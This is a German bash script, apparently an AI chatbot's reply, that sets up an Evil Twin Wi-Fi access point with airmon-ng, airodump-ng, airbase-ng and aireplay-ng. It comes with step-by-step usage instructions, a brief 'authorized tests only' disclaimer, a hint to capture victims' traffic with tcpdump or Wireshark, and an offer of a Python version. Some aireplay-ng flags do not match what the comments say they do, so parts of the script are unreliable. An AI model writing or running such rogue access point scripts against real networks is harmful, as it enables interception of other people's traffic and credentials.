#!/bin/bash

# Variablen anpassen
INTERFACE="wlan0"
CHANNEL=6
ESSID="EvilTwin-AP"
BSSID="00:11:22:33:44:55"   

# Schritt 1: Monitor-Modus aktivieren
echo "🔧 Monitor-Modus aktivieren..."
airmon-ng start $INTERFACE

# Schritt 2: Scannen (manuell)
echo "📡 Scanne WLAN-Netze..."
airodump-ng -c $CHANNEL --bssid $BSSID -w scan_results $INTERFACE 

# Schritt 3: Evil Twin AP erstellen
echo "📡 Evil Twin AP starten..."
airbase-ng -e "$ESSID" -c $CHANNEL $INTERFACE

# # Schritt 4: Clients an das Evil Twin-Netz binden
echo "🔁 Clients an Evil Twin binden..."
aireplay-ng -D -e "$ESSID" -c $BSSID $INTERFACE

# Schritt 5: (Optional) Redirects mit DNS/ARP
echo "🔄 Redirects aktivieren..."
aireplay-ng -F -e "$ESSID" -c $BSSID $INTERFACE

# Schritt 6: Beenden
echo "🛑 Drücke Strg+C, um abzubrechen..."
read -p "Drücke Enter, um den Monitor-Modus zu beenden..."

airmon-ng stop $INTERFACE


-- ### 📌 **So benutzt du das Skript**: 
1. Kopiere den Code in eine Datei: ```bash nano evil_twin.sh ``` 
2. Speichere und verlasse `nano` mit `Ctrl+O`, dann `Ctrl+X`. 
3. Mach es ausführbar: ```bash chmod +x evil_twin.sh ``` $
4. Führe es aus: ```bash ./evil_twin.sh ``` --- ### 📌 
**Hinweis**: - Ändere `BSSID`, `CHANNEL` und `ESSID` entsprechend deiner Ziele an. - 
Dieses Skript ist **nur für autorisierte Tests** gedacht (z. B. CTFs, Homelabs). - 
Für automatisierte Redirects oder Daten sammelst du mit `tcpdump` oder `wireshark`. Brauchst du ein **Python-Skript** als Alternative? 🤖
 